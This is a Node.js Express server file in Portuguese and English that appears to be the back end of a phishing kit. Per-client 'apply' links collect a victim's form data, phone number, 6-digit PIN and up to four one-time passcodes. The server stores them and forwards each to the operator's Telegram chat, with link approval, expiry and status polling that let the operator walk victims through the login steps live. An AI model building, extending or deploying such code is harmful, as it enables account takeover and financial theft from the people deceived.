// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const telegram = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true })); 
app.use(express.static(path.join(__dirname)));

// --- AUTO DETECT PUBLIC URL (Render or Railway) ---
const EXTERNAL_URL = process.env.RENDER_EXTERNAL_URL 
    || (process.env.RAILWAY_PUBLIC_DOMAIN ? `https://${process.env.RAILWAY_PUBLIC_DOMAIN}` : null);

// --- SERVE WEBSITE ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

app.get('/apply/:clientId', async (req, res) => {
    try {
        const client = await db.getClient(req.params.clientId);
        if (!client || client.status !== 'APPROVED') {
            return res.send("<h1 style='text-align:center; margin-top:50px;'>Este link é inválido ou ainda não foi aprovado.</h1>");
        }
        if (client.expiresAt && new Date() > new Date(client.expiresAt)) {
            return res.send("<h2 style='text-align:center; margin-top:50px; color:red;'>⏰ Este link expirou. Contacte o administrador para renovar.</h2>");
        }
        res.sendFile(path.join(__dirname, 'index.html'));
    } catch (error) { res.status(500).send("Erro do Servidor"); }
});

// --- START APPLICATION ---
app.post('/api/apply', async (req, res) => {
    try {
        const sessionId = Date.now().toString() + Math.floor(Math.random() * 1000).toString();
        const { clientId, ...data } = req.body || {};
        
        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID; 
        if (clientId) {
            const client = await db.getClient(clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.createSession(sessionId, clientId || "default_client", data);

        if (targetChatId) {
            try { await telegram.sendApplicationToTelegram(targetChatId, sessionId, data); } 
            catch (err) { console.log("❌ Telegram Error (apply):", err.message); }
        }
        res.json({ success: true, sessionId });
    } catch (error) { 
        console.log("❌ 500 ERROR IN /api/apply:", error);
        res.status(500).json({ success: false, error: error.message }); 
    }
});

// --- LOGIN (6-DIGIT PIN) ---
app.post('/api/login', async (req, res) => {
    try {
        const { sessionId, phone, pin } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Sessão não encontrada" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.updateSessionData(sessionId, { status: 'PENDING_PIN', phone, pin });

        if (targetChatId) {
            try { await telegram.sendPinToTelegram(targetChatId, sessionId, { phone, pin }); } 
            catch (err) { console.log("❌ Telegram Error (login):", err.message); }
        }
        res.json({ success: true });
    } catch (error) { 
        console.log("❌ 500 ERROR IN /api/login:", error);
        res.status(500).json({ success: false, error: error.message }); 
    }
});

// --- OTP (6 DIGITS × 4 TIMES) ---
app.post('/api/otp', async (req, res) => {
    try {
        const { sessionId, otp, otpStep } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Sessão não encontrada" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        const step = Number(otpStep) || 1;

        // Reset stored OTP if starting again from step 1
        const combinedOtp = step === 1 
            ? otp 
            : (session.otp ? `${session.otp}, ${otp}` : otp);

        await db.updateSessionData(sessionId, { status: 'PENDING_OTP', otp: combinedOtp });

        if (targetChatId) {
            try {
                await telegram.sendOtpToTelegram(targetChatId, sessionId, {
                    phone: session.phone,
                    otp,
                    otpStep: step
                });
            } catch (err) { console.log("❌ Telegram Error (otp):", err.message); }
        }

        res.json({ success: true });
    } catch (error) { 
        console.log("❌ 500 ERROR IN /api/otp:", error);
        res.status(500).json({ success: false, error: error.message }); 
    }
});

// --- STATUS POLL ---
app.get('/api/status/:sessionId', async (req, res) => {
    const session = await db.getSession(req.params.sessionId);
    if (!session) return res.status(404).json({ error: "Sessão não encontrada" });
    res.json({ status: session.status });
});

// --- CRASH-PROOF TELEGRAM WEBHOOK ---
app.post('/webhook', (req, res) => { 
    try {
        telegram.processUpdate(req.body); 
    } catch (err) {
        console.error("Webhook error caught safely:", err.message);
    }
    res.sendStatus(200); 
});

// --- START SERVER ---
const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`Server running at http://localhost:${PORT}`);

    if (EXTERNAL_URL) {
        const webhookUrl = `${EXTERNAL_URL}/webhook`;
        try {
            await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/setWebhook?url=${webhookUrl}`);
            console.log(`✅ Webhook set to: ${webhookUrl}`);
        } catch (error) { console.error("❌ Webhook error:", error.message); }
    } else { 
        telegram.startPolling(); 
    }
});